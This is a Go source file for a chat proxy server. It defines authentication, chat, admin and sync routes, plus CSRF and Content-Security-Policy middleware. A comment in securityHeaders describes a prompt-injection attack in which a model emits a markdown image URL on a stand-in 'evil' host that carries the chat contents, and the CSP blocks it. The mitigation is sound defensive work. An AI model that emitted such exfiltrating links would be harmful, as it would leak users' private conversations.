// Package server wires the HTTP surface (docs/architecture.md#layout):
//
//	/auth/*     login / logout / me
//	/api/*      models, chat (SSE), admin user management
//	/v1/*       auth-gated reverse proxy to CLIProxyAPI
//	/           embedded SPA
package server

import (
	"encoding/json"
	"io/fs"
	"net/http"
	"net/url"
	"strings"

	"cliproxy-chat/internal/agent"
	"cliproxy-chat/internal/auth"
	"cliproxy-chat/internal/config"
	"cliproxy-chat/internal/upstream"
	"cliproxy-chat/internal/users"
)

// UserStore is what the server needs from persistence (satisfied by *users.Store).
type UserStore interface {
	Create(name string, allowed []string) (*users.User, string, error)
	ByID(id int64) (*users.User, error)
	ByKey(key string) (*users.User, error)
	List() ([]*users.User, error)
	SetActive(id int64, active bool) error
	SetAllowed(id int64, models []string) error
	Delete(id int64) error
	RecordUsage(userID int64, model string, in, out int)
}

// ChatStore is the optional server-side conversation store (satisfied by *users.Store).
type ChatStore interface {
	ChatsSince(owner, since int64) ([]users.ChatItem, int64, bool, error)
	PutChat(owner int64, id string, updated int64, data []byte) (bool, error)
	DeleteChat(owner int64, id string, updated int64) error
}

type Server struct {
	chatStore ChatStore // nil = sync disabled
	cfg       *config.Config
	users     UserStore
	signer    *auth.Signer
	up        *upstream.Client
	agent     *agent.Agent
	login     *limiter
	chats     *inflight
}

func New(cfg *config.Config, st UserStore, up *upstream.Client, ag *agent.Agent) *Server {
	var cs ChatStore
	if c, ok := st.(ChatStore); ok && cfg.Sync {
		cs = c
	}
	return &Server{chatStore: cs, cfg: cfg, users: st, signer: auth.NewSigner(cfg.SessionSecret), up: up, agent: ag, login: newLimiter(), chats: newInflight()}
}

// Handler builds the router. spa is the embedded web/dist filesystem.
func (s *Server) Handler(spa fs.FS) http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("POST /auth/login", s.handleLogin)
	mux.HandleFunc("POST /auth/logout", s.handleLogout)
	mux.Handle("GET /auth/me", s.requireAuth(s.handleMe))

	mux.Handle("GET /api/models", s.requireAuth(s.handleModels))
	mux.Handle("POST /api/chat", s.requireAuth(s.handleChat))
	mux.Handle("GET /api/admin/users", s.requireAdmin(s.handleListUsers))
	mux.Handle("POST /api/admin/users", s.requireAdmin(s.handleCreateUser))
	mux.Handle("PATCH /api/admin/users/{id}", s.requireAdmin(s.handleUpdateUser))
	mux.Handle("DELETE /api/admin/users/{id}", s.requireAdmin(s.handleDeleteUser))

	if s.chatStore != nil {
		mux.Handle("GET /api/sync", s.requireAuth(s.handleSyncPull))
		mux.Handle("PUT /api/sync/{id}", s.requireAuth(s.handleSyncPut))
		mux.Handle("DELETE /api/sync/{id}", s.requireAuth(s.handleSyncDelete))
	}

	mux.Handle("GET /v1/models", s.requireAuth(s.handleV1Models))
	mux.Handle("/v1/", s.requireAuth(s.proxyHandler()))

	mux.Handle("/", spaHandler(spa))
	return securityHeaders(sameOrigin(mux))
}

// ---- middleware

// sameOrigin is CSRF defence-in-depth on top of SameSite=Strict cookies:
// state-changing requests that carry an Origin header must match our Host.
// (Non-browser API clients send no Origin and authenticate with Bearer keys.)
func sameOrigin(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet && r.Method != http.MethodHead && r.Method != http.MethodOptions {
			if o := r.Header.Get("Origin"); o != "" {
				u, err := url.Parse(o)
				if err != nil || u.Host != r.Host {
					writeErr(w, http.StatusForbidden, "cross-origin request blocked")
					return
				}
			}
		}
		next.ServeHTTP(w, r)
	})
}

func securityHeaders(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		h := w.Header()
		h.Set("X-Content-Type-Options", "nosniff")
		h.Set("Referrer-Policy", "no-referrer")
		h.Set("X-Frame-Options", "DENY")
		// Model output is rendered as markdown: no inline script, no remote code.
		// No remote images: a prompt-injected page could otherwise make the model emit
		// ![](https://evil/?q=<chat>) and the browser would leak it. data: = attachments.
		h.Set("Content-Security-Policy", "default-src 'self'; img-src 'self' data:; "+
			"style-src 'self' 'unsafe-inline'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'")
		next.ServeHTTP(w, r)
	})
}

// ---- helpers

func writeJSON(w http.ResponseWriter, status int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	json.NewEncoder(w).Encode(v)
}

func writeErr(w http.ResponseWriter, status int, msg string) {
	writeJSON(w, status, map[string]string{"error": msg})
}

func decode(w http.ResponseWriter, r *http.Request, v any, limit int64) bool {
	r.Body = http.MaxBytesReader(w, r.Body, limit)
	if err := json.NewDecoder(r.Body).Decode(v); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid request body")
		return false
	}
	return true
}

// spaHandler serves static files, falling back to index.html for client routes.
func spaHandler(spa fs.FS) http.Handler {
	files := http.FileServerFS(spa)
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		p := strings.TrimPrefix(r.URL.Path, "/")
		if p != "" {
			if _, err := fs.Stat(spa, p); err != nil {
				r.URL.Path = "/" // unknown path -> SPA shell
			}
		}
		if p == "sw.js" {
			w.Header().Set("Cache-Control", "no-cache") // always revalidate the service worker
		}
		files.ServeHTTP(w, r)
	})
}
